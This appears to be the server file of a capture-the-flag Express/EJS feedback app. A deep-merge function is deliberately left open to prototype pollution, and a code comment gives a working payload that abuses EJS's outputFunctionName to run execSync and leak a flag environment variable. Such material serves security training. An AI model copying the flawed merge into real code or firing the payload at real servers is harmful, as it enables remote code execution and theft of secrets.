const express = require('express');
const path = require('path');

const app = express();
const PORT = 3000;

app.set('view engine', 'ejs');
app.set('views', path.join(__dirname, 'views'));
app.use(express.urlencoded({ extended: true }));
app.use(express.json());

const feedbackStore = [];

function deepMerge(target, source) {
  for (const key in source) {
    if (source[key] && typeof source[key] === 'object' && !Array.isArray(source[key])) {
      if (!target[key] || typeof target[key] !== 'object') {
        target[key] = {};
      }
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

app.get('/', (req, res) => {
  res.render('index', { message: null, sample: '{"card":{"title":"Sprint Retro","note":"Great work team!"}}' });
});

app.post('/submit', (req, res) => {
  const nickname = (req.body.nickname || 'anonymous').toString();
  const rawConfig = req.body.config || '{}';

  let parsed;
  try {
    parsed = JSON.parse(rawConfig);
  } catch (e) {
    return res.render('index', { message: 'Invalid JSON payload.', sample: rawConfig });
  }

  const defaultCard = {
    card: {
      title: 'TeamPulse Receipt',
      note: 'Feedback saved successfully.'
    }
  };

  const renderConfig = deepMerge(defaultCard, parsed); // VULNERABLE: prototype_pollution

  const entry = {
    nickname,
    renderConfig,
    createdAt: new Date().toISOString()
  };

  feedbackStore.push(entry);

  res.redirect(`/preview/${feedbackStore.length - 1}`);
});

app.get('/preview/:id', (req, res) => {
  const id = Number(req.params.id);
  const entry = feedbackStore[id];

  if (!entry) {
    return res.status(404).send('<html><body style="background:#1a1a2e;color:#fff;font-family:Arial"><h2>Entry not found</h2></body></html>');
  }

  const viewData = {
    nickname: entry.nickname,
    createdAt: entry.createdAt,
    card: entry.renderConfig.card
  };

  // EXPLOIT_NOTES: Submit JSON with {"__proto__":{"outputFunctionName":"x;return process.mainModule.require('child_process').execSync('echo '+process.env.FLAG).toString();//"}} to pollute Object.prototype.
  // Then visit /preview/:id to force EJS compilation using polluted option and execute server-side JS, leaking FLAG.
  res.render('preview', viewData);
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`TeamPulse listening on http://0.0.0.0:${PORT}`);
});
